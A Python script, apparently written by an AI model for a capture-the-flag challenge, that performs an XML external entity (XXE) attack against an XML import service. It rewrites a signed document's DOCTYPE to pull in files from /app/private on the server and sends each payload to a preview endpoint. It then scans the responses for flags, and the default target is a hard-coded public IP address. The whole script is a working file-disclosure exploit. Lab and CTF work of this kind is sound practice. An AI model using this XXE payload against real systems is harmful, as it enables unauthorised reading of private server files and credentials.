#!/usr/bin/env python3
"""Meridian CTF — targeted, read-only Stage 9 investigation.

Reads a fresh public signed sample and uses ONLY /api/imports/preview to inspect
historical-authorization metadata candidates suggested by the published migration notes.
Checks whether /api/imports/reconcile changes when the read-only narrative is replaced
with known DTD entities (without touching signed instruction or active posting).

No /api/imports/commit requests. Python 3 standard library only.
This probe is unverified against the remote server in the assistant environment.
"""

import argparse
import datetime as dt
import json
import re
import time
import urllib.error
import urllib.request
import zipfile
from pathlib import Path

HOST_RE = re.compile(r"[A-Za-z0-9.-]+\Z")
FLAG_RE = re.compile(r"CTF365\{[^}\r\n]{1,400}\}", re.I)
DTD = b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">'
DOC = '/api/documents/CLR-2610-071.xml'
PREVIEW = '/api/imports/preview'
RECON = '/api/imports/reconcile'

# Excludes candidates already tested in Stages 2, 5 and 6.
# Constrained to the /app/private tree identified in the published DTD.
CANDIDATES = [
    '/app/private/authorization-history.xml',
    '/app/private/authorization-history.json',
    '/app/private/historic-authorization.xml',
    '/app/private/issuer-authorizations.xml',
    '/app/private/archive-replay.xml',
    '/app/private/archives.json',
    '/app/private/reconciliation-store.json',
    '/app/private/clearing-schema.xsd',
]

class Client:
    def __init__(self, base: str, delay: float, timeout: float):
        self.base = base.rstrip('/')
        self.delay = delay
        self.timeout = timeout
        self.last = 0.0
        self.events = []
        self.payloads = {}
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def send(self, name, method, path, body=None):
        wait = self.delay - (time.monotonic() - self.last)
        if wait > 0:
            time.sleep(wait)
        hdrs = {'User-Agent': 'Meridian-Stage9-Investigation/1.0',
                'Accept': 'application/json, application/xml, text/plain, */*'}
        if body is not None:
            hdrs['Content-Type'] = 'application/xml'
            self.payloads[name] = body
        req = urllib.request.Request(self.base+path, data=body, method=method, headers=hdrs)
        for attempt in range(2):
            self.last = time.monotonic()
            try:
                with self.opener.open(req, timeout=self.timeout) as resp:
                    status, raw = resp.status, resp.read(500_000)
            except urllib.error.HTTPError as ex:
                status, raw = ex.code, ex.read(500_000)
            except Exception as ex:
                status, raw = -1, f'{type(ex).__name__}: {ex}'.encode('utf-8'),
            if status != 429 or attempt:
                break
            print('[429] Rate limit: pausing before retry')
            time.sleep(8)
        txt = raw.decode('utf-8', 'replace')
        try:
            obj = json.loads(txt)
            if not isinstance(obj, dict): obj = {}
        except Exception:
            obj = {}
        event = {'name': name, 'method': method, 'path': path,
                 'status': status, 'response': txt,
                 'time': dt.datetime.now(dt.timezone.utc).isoformat()}
        self.events.append(event)
        return status, obj, txt

    def save(self, path):
        summary = []
        for e in self.events:
            try: obj = json.loads(e['response'])
            except Exception: obj = {}
            narrative = obj.get('narrative', '') if isinstance(obj,dict) else ''
            detail = obj.get('detail','') if isinstance(obj,dict) else ''
            summary.append(f"{e['status']:>3}  {e['name']:<41} "
                           + (f'narrative={len(narrative)} chars' if narrative else str(detail)[:170]))
        with zipfile.ZipFile(path, 'w', compression=zipfile.ZIP_DEFLATED) as z:
            z.writestr('trace.json', json.dumps(self.events, ensure_ascii=False, indent=2))
            z.writestr('summary.txt','\n'.join(summary)+'\n')
            for k,v in self.payloads.items():
                z.writestr('payloads/'+k+'.xml', v)
        print('\nSaved:', Path(path).resolve())


def xml_entity_probe(original: bytes, path: str) -> bytes:
    if DTD not in original or b'&footer;' not in original:
        raise ValueError('The public XML no longer has the expected DTD/footer')
    if not re.fullmatch(r'/app/private/[A-Za-z0-9_.-]+', path):
        raise ValueError('Out-of-scope path')
    newdtd = (b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd" '
              + b'[<!ENTITY historyProbe SYSTEM "file://' + path.encode('ascii') + b'">]>')
    return original.replace(DTD, newdtd, 1).replace(b'&footer;', b'&historyProbe;',1)


def main():
    p = argparse.ArgumentParser(description='Meridian CTF — narrow authorization audit (no commit)')
    p.add_argument('host', nargs='?', default='89.108.127.99')
    p.add_argument('port', nargs='?', type=int, default=8097)
    p.add_argument('--delay', type=float, default=2.3)
    p.add_argument('--timeout', type=float, default=15)
    p.add_argument('--output', default='meridian_stage9_dump.zip')
    p.add_argument('--no-reconcile', action='store_true', help='Only run read-only preview tests')
    args = p.parse_args()
    if not HOST_RE.fullmatch(args.host) or not 1 <= args.port <= 65535:
        p.error('Invalid host/port')
    if not 0 <= args.delay <= 30 or not 1 <= args.timeout <= 60:
        p.error('Invalid delay/timeout')

    c = Client(f'http://{args.host}:{args.port}', args.delay, args.timeout)
    status, _, text = c.send('fresh_signed_document', 'GET', DOC)
    if status != 200:
        print('Cannot retrieve fresh XML. HTTP', status)
        c.save(args.output)
        return
    original = text.encode('utf-8')
    if DTD not in original or b'&footer;' not in original or b'<ds:SignatureValue>' not in original:
        print('Unexpected XML structure: stopping without sending test payloads')
        c.save(args.output)
        return

    print('=== Check targeted local metadata via preview (no booking) ===')
    found = []
    for path in CANDIDATES:
        name = 'file_'+path.rsplit('/',1)[1].replace('.','_')
        status, obj, raw = c.send(name,'POST',PREVIEW,xml_entity_probe(original,path))
        narr = obj.get('narrative', '')
        detail = obj.get('detail', '')
        matches = FLAG_RE.findall(raw)
        if matches:
            print('*** FLAG IN SERVER RESPONSE:', *matches, '***')
        if status == 200 and isinstance(narr,str) and narr.strip():
            found.append((path,narr))
            print(f'[{status}] {path}  {len(narr)} characters: {narr[:350]!r}')
        else:
            print(f'[{status}] {path}: {detail or "no narrative (could be absent, empty or blocked)"}')

    if not args.no_reconcile:
        print('\n=== Check whether legitimate DTD narratives affect reconciliation ===')
        variants = [
            ('reconcile_original', original),
            ('reconcile_ledgerProfile', original.replace(b'&footer;',b'&ledgerProfile;',1)),
            ('reconcile_integrationCatalog', original.replace(b'&footer;',b'&integrationCatalog;',1)),
        ]
        for name, body in variants:
            status, obj, raw = c.send(name,'POST',RECON,body)
            print(f"[{status}] {name}: {obj.get('detail', obj.get('error', raw[:150]))}")
            if obj.get('reconciliation_token'):
                print('*** TOKEN RECEIVED: stored in trace.json; NO COMMIT SENT ***')

    if found:
        print('\nUseful contents:')
        for path, nar in found:
            print('\n---',path,'---\n',nar[:2000])
    else:
        print('\nNo nonempty readable metadata was found in the candidate paths.')
        print('An empty narrative is NOT proof that a file is absent.')
    c.save(args.output)

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print('\nInterrupted by operator')